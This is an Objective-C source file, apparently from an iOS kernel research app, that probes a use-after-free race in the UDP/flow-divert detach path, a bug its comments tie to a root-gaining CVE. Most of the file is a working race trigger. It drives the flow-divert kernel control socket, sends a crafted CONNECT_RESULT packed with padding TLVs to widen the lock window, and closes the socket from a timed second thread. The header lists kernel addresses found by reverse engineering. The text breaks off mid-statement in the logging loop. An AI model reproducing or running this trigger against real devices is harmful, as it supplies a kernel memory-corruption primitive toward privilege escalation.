// ProbeSndUAF.m
//
// iOS 27.3 UDP/flow-divert "detach vs in-progress send" UAF probe.
// Candidate fix for CVE-2026-132409 (Kernel, use-after-free -> gain root privileges).
//
// 27.3 kernel (com.apple.kernel, iPhone15,2) adds a new 53-insn helper at
//   0xfffffff00a5c0934  (string "inp_sndinprog_cnt"):
//     if (inp->inp_sndinprog_cnt == 0) return;
//     socket_lock(so, 1);
//     inp->inp_sndingprog_waiters++;
//     while (inp->inp_sndinprog_cnt > 0)
//         msleep(&inp->inp_sndinprog_cnt, inpcb_mtx, PSOCK, "inp_sndinprog_cnt", NULL);
//     inp->inp_sndingprog_waiters--;
// and calls it immediately before in_pcbdetach() in:
//   udp_detach   (27.3 0xfffffff00a61dc7c, 41 insn; 27.0.1 0xfffffff00a5a2e44 / 27.2 0xfffffff00a5e9af8, 39 insn)
//   udp_abort    (27.3 0xfffffff00a61e4c8, 27 insn; 27.0.1 0xfffffff00a5a3688 / 27.2 0xfffffff00a5ea33c, 25 insn)
//   udp6_detach  (27.3 0xfffffff00a6c7830)
//   udp6_abort   (27.3 0xfffffff00a6c805c)
//   flow_divert_sofreelastref        (27.3 0xfffffff00a625034, inline flow_divert_disconnect_socket)
//   flow_divert_handle_connect_result(27.3 0xfffffff00a628e98, inline flow_divert_disconnect_socket)
//   flow_divert_disconnect_socket    (27.3 0xfffffff00a62e464)
//   flow_divert_close_all            (27.3 0xfffffff00a62ea28)
//   flow_divert close/detach path    (27.3 0xfffffff00a62f5d8)
// 26.7.4 does not have this change; 27.2 does not either -> 27-only fix.
//
// Trigger (inside app sandbox):
//   kctl socket connect(com.apple.flow-divert, 0x0FFFFFFF)  -> in-process group unit U
//   UDP socket + setsockopt(SOL_SOCKET, SO_FLOW_DIVERT_TOKEN) TLV CTL_UNIT = 0x0FFFFFFF
//   sendto() buffers a datagram in so_snd (flow-divert send_window is 0) and the kernel
//   enqueues a FLOW_DIVERT_PKT_CONNECT packet on our kctl socket.
//   We read CONNECT (conn_id) and send back FLOW_DIVERT_PKT_CONNECT_RESULT with
//   ERROR_CODE != 0. In the context of our send() on the kctl fd the kernel runs
//   flow_divert_handle_connect_result -> flow_divert_disable:
//     restores the UDP protosw, flushes the buffered datagram through pru_send =
//     udp_send -> udp_output (increments inp_sndinprog_cnt, drops the socket lock
//     around ip_output()).
//   A second thread calls close(udp_fd). The kctl writer holds no reference on the
//   UDP file, so close() does not wait for the in-flight udp_output: soclose ->
//   soclose_locked -> pru_detach = udp_detach -> in_pcbdetach while udp_output is
//   inside ip_output with the socket lock released.
//   On 27.0.1/27.2 udp_detach does not wait for inp_sndinprog_cnt; on 27.3 it drains.
//
// To make the overlap easy to hit, the CONNECT_RESULT packet carries hundreds of
// dummy TLVs (type 0xEE) in front of the real TLVs. handle_connect_result holds the
// socket mutex while it scans the packet for 7 TLV types (O(dummy_count) each),
// which keeps the socket lock held for hundreds of microseconds. The closer thread
// arrives while the kctl writer holds the socket mutex, blocks on the mutex, and is
// handed the lock exactly at udp_output's socket_unlock() before ip_output().
//
// Everything is best-effort and logged to probe.log; a panic is the interesting result.

#import <Foundation/Foundation.h>
#if __has_include(<pthread/qos.h>)
#include <pthread/qos.h>
#endif
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/socket.h>
#import <sys/ioctl.h>
#import <sys/time.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <ifaddrs.h>
#import <net/if.h>
#import <poll.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef PF_SYSTEM
#define PF_SYSTEM 32
#endif
#ifndef AF_SYSTEM
#define AF_SYSTEM 32
#endif
#ifndef SYSPROTO_CONTROL
#define SYSPROTO_CONTROL 2
#endif
#ifndef AF_SYS_CONTROL
#define AF_SYS_CONTROL 2
#endif

#define SND_MAX_KCTL_NAME 96
#define SND_CTLIOCGINFO   0xC0644E03u
#define SND_FD_SENTINEL   0x0FFFFFFFu

#define SND_SO_FLOW_DIVERT_TOKEN 0x1106
#ifndef IP_BOUND_IF
#define IP_BOUND_IF 25
#endif
#define SND_TLV_CTL_UNIT         10
#define SND_TLV_ERROR_CODE       5
#define SND_TLV_SPACE_AVAILABLE  9
#define SND_PKT_CONNECT          1
#define SND_PKT_CONNECT_RESULT   2

#define SND_PAD_TLVS    384          /* 384 * 9 = 3456 bytes of dummy TLVs */
#define SND_DEFAULT_PORT 9
#define SND_TEST_DEST   "203.0.113.1" /* TEST-NET-3 (no local-network prompt) */
#define SND_RESULT_PAD  "11"         /* pad TLVs for normal result; 00 = no pad */

#define SND_MAX_SECS    25.0

struct snd_sockaddr_ctl {
    uint8_t  sc_len;
    uint8_t  sc_family;
    uint16_t ss_sysaddr;
    uint32_t sc_id;
    uint32_t sc_unit;
    uint32_t sc_reserved[5];
};
_Static_assert(sizeof(struct snd_sockaddr_ctl) == 32, "sockaddr_ctl size");

struct snd_ctl_info {
    uint32_t ctl_id;
    char     ctl_name[SND_MAX_KCTL_NAME];
};
_Static_assert(sizeof(struct snd_ctl_info) == 100, "ctl_info size");

static double snd_now_s(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static inline uint64_t snd_now_ns(void) {
    return clock_gettime_nsec_np(CLOCK_UPTIME_RAW);
}

static inline void snd_pause(void) {
#if defined(__aarch64__)
    __asm__ volatile("yield" ::: "memory");
#else
    __asm__ volatile("" ::: "memory");
#endif
}

static void snd_write_last(NSString *s) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return;
    NSString *p = [docs[0] stringByAppendingPathComponent:@"last_case.txt"];
    [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

static int snd_kctl_sock(void) {
    return socket(PF_SYSTEM, SOCK_DGRAM, SYSPROTO_CONTROL);
}

static uint32_t snd_resolve(const char *name, int *out_err) {
    int fd = snd_kctl_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return 0;
    }
    struct snd_ctl_info ci;
    memset(&ci, 0, sizeof ci);
    strncpy(ci.ctl_name, name, SND_MAX_KCTL_NAME - 1);
    errno = 0;
    int r = ioctl(fd, SND_CTLIOCGINFO, &ci);
    int ee = errno;
    close(fd);
    if (out_err) *out_err = ee;
    return (r == 0) ? ci.ctl_id : 0;
}

// returns fd >= 0; *out_unit = assigned sc_unit (read via getpeername; kern_control
// has no getsockname).
static int snd_connect_unit(uint32_t cid, uint32_t unit_in, uint32_t *out_unit, int *out_err) {
    int fd = snd_kctl_sock();
    if (fd < 0) {
        if (out_err) *out_err = errno;
        return -1;
    }
    struct snd_sockaddr_ctl sc;
    memset(&sc, 0, sizeof sc);
    sc.sc_len = sizeof sc;
    sc.sc_family = AF_SYSTEM;
    sc.ss_sysaddr = AF_SYS_CONTROL;
    sc.sc_id = cid;
    sc.sc_unit = unit_in;
    errno = 0;
    int r = connect(fd, (struct sockaddr *)&sc, sizeof sc);
    int ee = errno;
    if (r != 0) {
        if (out_err) *out_err = ee;
        close(fd);
        return -1;
    }
    if (out_unit) {
        struct snd_sockaddr_ctl got;
        socklen_t gl = sizeof got;
        memset(&got, 0, sizeof got);
        if (getpeername(fd, (struct sockaddr *)&got, &gl) == 0 && gl >= 16) {
            *out_unit = got.sc_unit;
        } else {
            *out_unit = 0xFFFFFFFEu;
        }
    }
    if (out_err) *out_err = 0;
    return fd;
}

static size_t snd_put_tlv(uint8_t *p, uint8_t type, const void *val, uint32_t len) {
    uint32_t be = htonl(len);
    p[0] = type;
    memcpy(p + 1, &be, 4);
    if (len && val) memcpy(p + 5, val, len);
    return (size_t)5 + len;
}

// token for setsockopt(SO_FLOW_DIVERT_TOKEN): just a TLV list, no header.
static size_t snd_build_token(uint8_t *buf, uint32_t ctl_unit_host) {
    uint32_t cu = htonl(ctl_unit_host);
    return snd_put_tlv(buf, SND_TLV_CTL_UNIT, &cu, 4);
}

// Build FLOW_DIVERT_PKT_CONNECT_RESULT:
//   hdr { u8 packet_type = 2; u8 pad[3]; u32 conn_id (network order as received) }
//   [pad_count x dummy TLV type 0xEE len 4]
//   TLV ERROR_CODE (5) = 1
//   TLV SPACE_AVAILABLE (9) = 0
static size_t snd_build_result(uint8_t *buf, size_t cap, uint32_t conn_id_be,
                               int pad_count, uint32_t err_host) {
    if (cap < 64) return 0;
    memset(buf, 0, 8);
    buf[0] = SND_PKT_CONNECT_RESULT;
    memcpy(buf + 4, &conn_id_be, 4);
    size_t off = 8;
    uint32_t zero = 0;
    for (int i = 0; i < pad_count; i++) {
        if (off + 9 + 18 > cap) return 0;
        off += snd_put_tlv(buf + off, 0xEE, &zero, 4);
    }
    if (off + 18 > cap) return 0;
    uint32_t eb = htonl(err_host ? err_host : 1);
    uint32_t sb = htonl(0);
    off += snd_put_tlv(buf + off, SND_TLV_ERROR_CODE, &eb, 4);
    off += snd_put_tlv(buf + off, SND_TLV_SPACE_AVAILABLE, &sb, 4);
    return off;
}

// GROUP_INIT (packet type 6, conn_id 0):
//   TLV TOKEN_KEY (17) = 16 arbitrary bytes (required, size 1..1024)
//   TLV FLAGS (29)     = FLOW_DIVERT_GROUP_FLAG_NO_APP_MAP (1) in host byte order
//   (kernel handle_group_init stores the 4 flag bytes raw, no ntohl; on arm64 LE
//    the bytes must be 01 00 00 00, otherwise flow_divert_add_proc_info fails
//    the signing-id trie check with EPERM on the first sendto).
static size_t snd_build_group_init(uint8_t *buf, size_t cap) {
    if (cap < 64) return 0;
    memset(buf, 0, 8);
    buf[0] = 6; /* FLOW_DIVERT_PKT_GROUP_INIT; conn_id = 0 */
    size_t off = 8;
    uint8_t key[16];
    memset(key, 0x42, sizeof key);
    off += snd_put_tlv(buf + off, 17, key, sizeof key);
    uint32_t flags_le = 1; /* FLOW_DIVERT_GROUP_FLAG_NO_APP_MAP, host order */
    off += snd_put_tlv(buf + off, 29, &flags_le, sizeof flags_le);
    return off;
}

static int snd_send_group_init(int kfd, const char *tag) {
    uint8_t buf[128];
    size_t n = snd_build_group_init(buf, sizeof buf);
    errno = 0;
    ssize_t r = send(kfd, buf, n, 0);
    int e = errno;
    [[ProbeLog shared] log:@"snduaf: %s group_init len=%zu -> %zd errno=%d(%s)", tag, n, r, e, strerror(e)];
    return r == (ssize_t)n;
}

// Read packets from kctl fd until a CONNECT packet (type 1) is found.
// Returns: 1 = got CONNECT (*out_conn_be = conn_id network order), 0 = timeout/other.
static int snd_recv_connect(int kfd, uint32_t *out_conn_be, int timeout_ms,
                            uint8_t *first_bytes, int *out_len, int *out_type,
                            int *out_discarded) {
    double t0 = snd_now_s();
    int discarded = 0;
    for (int tries = 0; tries < 6; tries++) {
        int remain = timeout_ms - (int)((snd_now_s() - t0) * 1000.0);
        if (remain < 0) remain = 0;
        struct pollfd pfd;
        pfd.fd = kfd;
        pfd.events = POLLIN;
        pfd.revents = 0;
        int pr = poll(&pfd, 1, remain);
        if (pr <= 0 || !(pfd.revents & POLLIN)) break;
        uint8_t buf[4096];
        errno = 0;
        ssize_t n = recv(kfd, buf, sizeof buf, 0);
        if (n < 0) break;
        if (out_type) *out_type = (n > 0) ? buf[0] : -1;
        if (out_len) *out_len = (int)n;
        if (first_bytes) {
            int c = (int)n < 16 ? (int)n : 16;
            memcpy(first_bytes, buf, c);
        }
        if (n >= 8 && buf[0] == SND_PKT_CONNECT) {
            memcpy(out_conn_be, buf + 4, 4);
            if (out_discarded) *out_discarded = discarded;
            return 1;
        }
        discarded++;
    }
    if (out_discarded) *out_discarded = discarded;
    return 0;
}

static int g_snd_ifindex = 0;
static char g_snd_ifname[IFNAMSIZ + 1] = "";
static int g_snd_boundif_logged = 0;

// Find the interface index the kernel would use to reach dst: connect() a UDP
// socket to dst (no packets), getsockname() -> local IPv4 -> getifaddrs match.
static int snd_find_ifindex(struct sockaddr_in *dst, char *name_out, size_t name_cap) {
    int ifindex = 0;
    name_out[0] = 0;
    int tf = socket(AF_INET, SOCK_DGRAM, 0);
    if (tf >= 0) {
        if (connect(tf, (struct sockaddr *)dst, sizeof *dst) == 0) {
            struct sockaddr_in local;
            socklen_t ll = sizeof local;
            memset(&local, 0, sizeof local);
            if (getsockname(tf, (struct sockaddr *)&local, &ll) == 0 && local.sin_addr.s_addr != 0) {
                struct ifaddrs *ifa = NULL;
                if (getifaddrs(&ifa) == 0) {
                    for (struct ifaddrs *p = ifa; p; p = p->ifa_next) {
                        if (!p->ifa_addr || p->ifa_addr->sa_family != AF_INET) continue;
                        struct sockaddr_in *sin = (struct sockaddr_in *)(void *)p->ifa_addr;
                        if (sin->sin_addr.s_addr == local.sin_addr.s_addr) {
                            unsigned idx = if_nametoindex(p->ifa_name);
                            if (idx) {
                                ifindex = (int)idx;
                                strncpy(name_out, p->ifa_name, name_cap - 1);
                                name_out[name_cap - 1] = 0;
                                break;
                            }
                        }
                    }
                    freeifaddrs(ifa);
                }
            }
        }
        close(tf);
    }
    if (!ifindex) {
        struct ifaddrs *ifa = NULL;
        if (getifaddrs(&ifa) == 0) {
            const char *pref[3] = { "en0", "pdp_ip0", "lo0" };
            for (int k = 0; k < 3 && !ifindex; k++) {
                for (struct ifaddrs *p = ifa; p; p = p->ifa_next) {
                    if ((p->ifa_flags & IFF_UP) == 0) continue;
                    if (p->ifa_addr && p->ifa_addr->sa_family != AF_INET) continue;
                    if (strcmp(p->ifa_name, pref[k]) == 0) {
                        unsigned idx = if_nametoindex(p->ifa_name);
                        if (idx) {
                            ifindex = (int)idx;
                            strncpy(name_out, p->ifa_name, name_cap - 1);
                            name_out[name_cap - 1] = 0;
                            break;
                        }
                    }
                }
            }
            freeifaddrs(ifa);
        }
    }
    return ifindex;
}

static int snd_make_udp(struct sockaddr_in *dst, int use_options, int *out_opt_err,
                        int *out_sndbuf_err) {
    int u = socket(AF_INET, SOCK_DGRAM, 0);
    if (u < 0) return -1;
    if (out_opt_err) *out_opt_err = 0;
    if (out_sndbuf_err) *out_sndbuf_err = 0;
    int sndbuf = 32768;
    if (setsockopt(u, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof sndbuf) != 0) {
        if (out_sndbuf_err) *out_sndbuf_err = errno;
    }
    if (use_options) {
        uint8_t opts[4] = { 1, 1, 1, 0 }; /* NOP,NOP,NOP,EOL */
        if (setsockopt(u, IPPROTO_IP, IP_OPTIONS, opts, sizeof opts) != 0) {
            if (out_opt_err) *out_opt_err = errno;
        }
    }
    if (g_snd_ifindex > 0) {
        int idx = g_snd_ifindex;
        if (setsockopt(u, IPPROTO_IP, IP_BOUND_IF, &idx, sizeof idx) != 0) {
            if (out_sndbuf_err && *out_sndbuf_err == 0) *out_sndbuf_err = errno;
        }
    }
    struct sockaddr_in any;
    memset(&any, 0, sizeof any);
    any.sin_len = sizeof any;
    any.sin_family = AF_INET;
    any.sin_port = 0;
    any.sin_addr.s_addr = htonl(INADDR_ANY);
    (void)bind(u, (struct sockaddr *)&any, sizeof any);
    if (!g_snd_boundif_logged) {
        g_snd_boundif_logged = 1;
        [[ProbeLog shared] log:@"snduaf: mkudp ifindex=%d(%s) ip_options_err=%d sndbuf_or_boundif_err=%d",
            g_snd_ifindex, g_snd_ifname, out_opt_err ? *out_opt_err : -1,
            out_sndbuf_err ? *out_sndbuf_err : -1];
    }
    (void)dst;
    return u;
}

// One complete flow-divert disable (no race) to validate every step on this device.
static void snd_single_shot(int kfd, uint32_t kunit, struct sockaddr_in *dst,
                            uint32_t token_unit, const char *tag) {
    int opt_err = 0, sb_err = 0;
    int u = snd_make_udp(dst, 1, &opt_err, &sb_err);
    if (u < 0) {
        [[ProbeLog shared] log:@"snduaf: %s socket() failed errno=%d", tag, errno];
        return;
    }
    uint8_t tok[32];
    size_t tlen = snd_build_token(tok, token_unit);
    errno = 0;
    int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
    int te = errno;
    [[ProbeLog shared] log:@"snduaf: %s token unit=%#x -> ret=%d errno=%d(%s) [opt_err=%d sndbuf_err=%d]",
        tag, token_unit, tr, te, strerror(te), opt_err, sb_err];
    if (tr != 0) { close(u); return; }

    static uint8_t payload[8192];
    memset(payload, 0x41, sizeof payload);
    errno = 0;
    ssize_t sr = sendto(u, payload, 8192, 0, (struct sockaddr *)dst, sizeof *dst);
    int se = errno;
    [[ProbeLog shared] log:@"snduaf: %s sendto(8192) -> %zd errno=%d(%s)", tag, sr, se, strerror(se)];
    if (sr <= 0) { close(u); return; }

    uint8_t first[16] = {0};
    int n = -1, type = -1, disc = -1;
    uint32_t conn_be = 0;
    int got = snd_recv_connect(kfd, &conn_be, 100, first, &n, &type, &disc);
    uint32_t conn_host = ntohl(conn_be);
    [[ProbeLog shared] log:@"snduaf: %s recv_connect got=%d n=%d type=%d disc=%d conn_id=%u hdr=%02x%02x%02x%02x %02x%02x%02x%02x",
        tag, got, n, type, disc, conn_host,
        first[0], first[1], first[2], first[3], first[4], first[5], first[6], first[7]];
    if (!got) { close(u); return; }

    uint8_t result[128];
    size_t rlen = snd_build_result(result, sizeof result, conn_be, 0, 1);
    errno = 0;
    ssize_t kr = send(kfd, result, rlen, 0);
    int ke = errno;
    [[ProbeLog shared] log:@"snduaf: %s send(kctl CONNECT_RESULT err=1 len=%zu) -> %zd errno=%d(%s)",
        tag, rlen, kr, ke, strerror(ke)];

    // If flow_divert_disable succeeded, so_proto is UDP again and a small sendto works.
    errno = 0;
    ssize_t vr = sendto(u, payload, 5, 0, (struct sockaddr *)dst, sizeof *dst);
    int ve = errno;
    [[ProbeLog shared] log:@"snduaf: %s post-disable sendto(5) -> %zd errno=%d(%s) %s",
        tag, vr, ve, strerror(ve), (vr == 5) ? "(disable OK)" : "(disable may have failed / detached)"];

    close(u);
}

// ---------------------------------------------------------------------------
// Race threads
// ---------------------------------------------------------------------------
static atomic_int g_closer_req;
static atomic_int g_closer_done;
static atomic_int g_closer_fd;
static atomic_uint_fast64_t g_closer_delay_ns;
static atomic_uint_fast64_t g_sig_ns;
static atomic_int g_closer_errno;
static atomic_uint_fast64_t g_c0_ns;
static atomic_uint_fast64_t g_c1_ns;
static atomic_int g_closer_stop;

static void *snd_closer_thread(void *arg) {
    (void)arg;
#if defined(__APPLE__)
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INTERACTIVE, 0);
#endif
    int seen = 0;
    for (;;) {
        int req;
        for (;;) {
            req = atomic_load_explicit(&g_closer_req, memory_order_acquire);
            if (req != seen) break;
            if (atomic_load_explicit(&g_closer_stop, memory_order_relaxed)) return NULL;
            snd_pause();
        }
        seen = req;
        int fd = atomic_load_explicit(&g_closer_fd, memory_order_relaxed);
        uint64_t delay = atomic_load_explicit(&g_closer_delay_ns, memory_order_relaxed);
        uint64_t sig = atomic_load_explicit(&g_sig_ns, memory_order_relaxed);
        uint64_t target = sig + delay;
        while ((int64_t)(snd_now_ns() - target) < 0) {
            snd_pause();
        }
        atomic_store_explicit(&g_c0_ns, snd_now_ns(), memory_order_relaxed);
        errno = 0;
        int r = close(fd);
        int e = (r == 0) ? 0 : errno;
        atomic_store_explicit(&g_closer_errno, e, memory_order_relaxed);
        atomic_store_explicit(&g_c1_ns, snd_now_ns(), memory_order_relaxed);
        atomic_store_explicit(&g_closer_done, req, memory_order_release);
    }
}

#define SND_NBUCKET 16
struct snd_bstat {
    uint64_t n, early, inside, late, send_err, close_err;
    uint64_t cb[5]; /* close duration buckets: <10, 10-30, 30-100, 100-300, >=300 us */
    uint64_t sum_send_us, sum_close_us;
};

static int snd_cbucket(double us) {
    if (us < 10.0) return 0;
    if (us < 30.0) return 1;
    if (us < 100.0) return 2;
    if (us < 300.0) return 3;
    return 4;
}

void ProbeSndUAF(void) {
    [[ProbeLog shared] log:@"snduaf: start"];
    snd_write_last(@"snduaf: begin");

    int ie = 0;
    uint32_t fd_id = snd_resolve("com.apple.flow-divert", &ie);
    [[ProbeLog shared] log:@"snduaf: resolve flow-divert id=%u errno=%d", fd_id, ie];
    if (!fd_id) return;

    uint32_t kunit = 0;
    int ce = 0;
    int kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &kunit, &ce);
    [[ProbeLog shared] log:@"snduaf: kctl connect sentinel -> %s fd=%d unit=%u errno=%d(%s)",
        kfd >= 0 ? "OK" : "FAIL", kfd, kunit, ce, strerror(ce)];
    if (kfd < 0) return;
    snd_send_group_init(kfd, "init");

    // Destination reachability test (plain UDP socket)
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_len = sizeof dst;
    dst.sin_family = AF_INET;
    dst.sin_port = htons(SND_DEFAULT_PORT);
    dst.sin_addr.s_addr = inet_addr(SND_TEST_DEST);
    {
        int tf = socket(AF_INET, SOCK_DGRAM, 0);
        uint8_t b[8] = {0};
        errno = 0;
        ssize_t r1 = sendto(tf, b, sizeof b, 0, (struct sockaddr *)&dst, sizeof dst);
        int e1 = errno;
        [[ProbeLog shared] log:@"snduaf: plain UDP sendto(%s:%d) -> %zd errno=%d(%s)",
            SND_TEST_DEST, SND_DEFAULT_PORT, r1, e1, strerror(e1)];
        if (r1 < 0) {
            memset(&dst, 0, sizeof dst);
            dst.sin_len = sizeof dst;
            dst.sin_family = AF_INET;
            dst.sin_port = htons(9);
            dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            errno = 0;
            ssize_t r2 = sendto(tf, b, sizeof b, 0, (struct sockaddr *)&dst, sizeof dst);
            int e2 = errno;
            [[ProbeLog shared] log:@"snduaf: plain UDP sendto(127.0.0.1:9) -> %zd errno=%d(%s)",
                r2, e2, strerror(e2)];
        }
        close(tf);
    }
    g_snd_ifindex = snd_find_ifindex(&dst, g_snd_ifname, sizeof g_snd_ifname);
    [[ProbeLog shared] log:@"snduaf: route ifindex=%d name=\"%s\"", g_snd_ifindex, g_snd_ifname];

    // Stage A: full single-shot capability check with small packet
    snd_single_shot(kfd, kunit, &dst, SND_FD_SENTINEL, "stageA");
    // If sentinel token failed inside stageA, try token with assigned unit next round only if needed
    // (stageA logs result; race phase always tries sentinel first, then unit).

    // Start closer thread
    atomic_store(&g_closer_req, 0);
    atomic_store(&g_closer_done, 0);
    atomic_store(&g_closer_stop, 0);
    pthread_t cth;
    if (pthread_create(&cth, NULL, snd_closer_thread, NULL) != 0) {
        [[ProbeLog shared] log:@"snduaf: pthread_create closer failed"];
        close(kfd);
        return;
    }

    struct snd_bstat bs[SND_NBUCKET];
    memset(bs, 0, sizeof bs);
    uint64_t rounds = 0, token_fail = 0, recv_fail = 0, badpkt = 0, send_err = 0, close_err = 0;
    uint64_t early = 0, inside = 0, late = 0, stuck = 0, detail_logs = 0;
    uint64_t cb_all[5] = {0};
    int use_unit_token = 0;

    static uint8_t payload[16384];
    memset(payload, 0x41, sizeof payload);
    size_t plen = 12000;
    int use_options = 1;

    double t_start = snd_now_s();
    double t_end = t_start + SND_MAX_SECS;
    double t_last_log = t_start;
    int seq = 0;
    int krounds = 0;
    int token_fail_logged = 0;

    snd_write_last(@"snduaf: race loop");
    [[ProbeLog shared] log:@"snduaf: race start pad_tlvs=%d secs=%.0f", SND_PAD_TLVS, SND_MAX_SECS];

    while (snd_now_s() < t_end) {
        // refresh kctl group periodically (closes any leaked flows too)
        if (krounds >= 256) {
            close(kfd);
            uint32_t ku2 = 0; int ce2 = 0;
            kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &ku2, &ce2);
            if (kfd < 0) {
                [[ProbeLog shared] log:@"snduaf: kctl reconnect FAIL errno=%d(%s) at round=%llu", ce2, strerror(ce2), rounds];
                break;
            }
            kunit = ku2;
            krounds = 0;
            snd_send_group_init(kfd, "reinit");
        }

        int opt_err = 0, sb_err = 0;
        int u = snd_make_udp(&dst, use_options, &opt_err, &sb_err);
        if (u < 0) { token_fail++; continue; }

        uint8_t tok[32];
        uint32_t tunit = use_unit_token ? kunit : SND_FD_SENTINEL;
        size_t tlen = snd_build_token(tok, tunit);
        errno = 0;
        int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
        int te = errno;
        if (tr != 0 && !use_unit_token) {
            // fallback: token with the assigned in-process unit
            use_unit_token = 1;
            tunit = kunit;
            tlen = snd_build_token(tok, tunit);
            errno = 0;
            tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
            te = errno;
        }
        if (tr != 0) {
            token_fail++;
            if (token_fail_logged < 6) {
                token_fail_logged++;
                [[ProbeLog shared] log:@"snduaf: token setsockopt FAIL unit=%#x errno=%d(%s)", tunit, te, strerror(te)];
            }
            close(u);
            continue;
        }

        errno = 0;
        ssize_t sr0 = sendto(u, payload, plen, 0, (struct sockaddr *)&dst, sizeof dst);
        int se0 = errno;
        if (sr0 != (ssize_t)plen) {
            // maybe send buffer too small; try smaller payload once and remember
            if (token_fail_logged < 8) {
                token_fail_logged++;
                [[ProbeLog shared] log:@"snduaf: sendto(%zu) -> %zd errno=%d(%s); fallback plen=4000",
                    plen, sr0, se0, strerror(se0)];
            }
            plen = 4000;
            errno = 0;
            sr0 = sendto(u, payload, plen, 0, (struct sockaddr *)&dst, sizeof dst);
            se0 = errno;
            if (sr0 != (ssize_t)plen) {
                token_fail++;
                close(u);
                continue;
            }
        }
        // second buffered datagram (so the flush loop runs pru_send more than once)
        size_t plen2 = plen;
        (void)sendto(u, payload, plen2, 0, (struct sockaddr *)&dst, sizeof dst);

        uint8_t first[16] = {0};
        int n = -1, type = -1, disc = -1;
        uint32_t conn_be = 0;
        int got = snd_recv_connect(kfd, &conn_be, 30, first, &n, &type, &disc);
        if (!got) {
            recv_fail++;
            if (recv_fail <= 6) {
                [[ProbeLog shared] log:@"snduaf: recv CONNECT fail n=%d type=%d disc=%d", n, type, disc];
            }
            close(u);
            continue;
        }

        static uint8_t rbuf[8192];
        size_t rlen = snd_build_result(rbuf, sizeof rbuf, conn_be, SND_PAD_TLVS, 1);
        if (rlen == 0) { close(u); continue; }

        // delay sweep: 20us .. 260us in 20us buckets (bucket = delay_us/20 -> 1..12)
        int b = (int)(rounds % SND_NBUCKET);
        uint32_t jit = (uint32_t)(rand() % 20000);
        uint64_t delay_ns = (uint64_t)(b * 20000 + jit); /* 0..300us, uniform-ish per bucket */
        int bidx = (int)(delay_ns / 20000); if (bidx >= SND_NBUCKET) bidx = SND_NBUCKET - 1;

        atomic_store_explicit(&g_closer_fd, u, memory_order_relaxed);
        atomic_store_explicit(&g_closer_delay_ns, delay_ns, memory_order_relaxed);
        uint64_t tsig = snd_now_ns();
        atomic_store_explicit(&g_sig_ns, tsig, memory_order_relaxed);
        int myseq = ++seq;
        atomic_store_explicit(&g_closer_req, myseq, memory_order_release);

        uint64_t ts0 = snd_now_ns();
        errno = 0;
        ssize_t kr = send(kfd, rbuf, rlen, 0);
        int ke = errno;
        uint64_t ts1 = snd_now_ns();

        // wait for closer
        uint64_t w0 = snd_now_ns();
        int done;
        for (;;) {
            done = atomic_load_explicit(&g_closer_done, memory_order_acquire);
            if (done == myseq) break;
            if (snd_now_ns() - w0 > 30000000ull) break; /* 30ms */
            snd_pause();
        }
        if (done != myseq) {
            stuck++;
            [[ProbeLog shared] log:@"snduaf: closer STUCK seq=%d round=%llu fd=%d delay=%lluns", myseq, rounds, u, (unsigned long long)delay_ns];
            break;
        }
        uint64_t tc0 = atomic_load_explicit(&g_c0_ns, memory_order_relaxed);
        uint64_t tc1 = atomic_load_explicit(&g_c1_ns, memory_order_relaxed);
        int cerr = atomic_load_explicit(&g_closer_errno, memory_order_relaxed);

        double send_us = (double)(ts1 - ts0) / 1000.0;
        double close_us = (double)(tc1 - tc0) / 1000.0;
        double cstart_rel_us = ((double)tc0 - (double)ts0) / 1000.0;
        double cend_rel_us = ((double)tc1 - (double)ts0) / 1000.0;
        int is_early = (tc1 < ts0);
        int is_late = (tc0 > ts1);
        int is_inside = (tc0 >= ts0 && tc1 <= ts1);

        if (is_early) early++;
        if (is_late) late++;
        if (is_inside) inside++;
        if (kr != (ssize_t)rlen) send_err++;
        if (cerr != 0) {
            close_err++;
            if (close_err <= 6) {
                [[ProbeLog shared] log:@"snduaf: close errno=%d (%s) round=%llu", cerr, strerror(cerr), rounds];
            }
            close(u); /* closer failed to close it */
        }

        struct snd_bstat *st = &bs[bidx];
        st->n++;
        if (is_early) st->early++;
        if (is_late) st->late++;
        if (is_inside) st->inside++;
        if (kr != (ssize_t)rlen) st->send_err++;
        if (cerr != 0) st->close_err++;
        st->cb[snd_cbucket(close_us)]++;
        st->sum_send_us += (uint64_t)send_us;
        st->sum_close_us += (uint64_t)close_us;
        cb_all[snd_cbucket(close_us)]++;

        if (detail_logs < 14 || (is_inside && detail_logs < 40) || close_us > 150.0) {
            if (detail_logs < 40) {
                detail_logs++;
                [[ProbeLog shared] log:@"snduaf: r=%llu delay=%.1fus cstart=%+.1f cend=%+.1f send=%.1fus close=%.1fus%s%s%s",
                    rounds, (double)delay_ns / 1000.0, cstart_rel_us, cend_rel_us,
                    send_us, close_us,
                    is_early ? " EARLY" : "", is_inside ? " INSIDE" : "", is_late ? " LATE" : ""];
            }
        }

        rounds++;
        krounds++;

        double tn = snd_now_s();
        if (tn - t_last_log >= 1.0) {
            t_last_log = tn;
            [[ProbeLog shared] log:@"snduaf: t=%.0fs rounds=%llu tfail=%llu rfail=%llu bad=%llu serr=%llu cerr=%llu early=%llu inside=%llu late=%llu | close_us <10:%llu 10-30:%llu 30-100:%llu 100-300:%llu >=300:%llu",
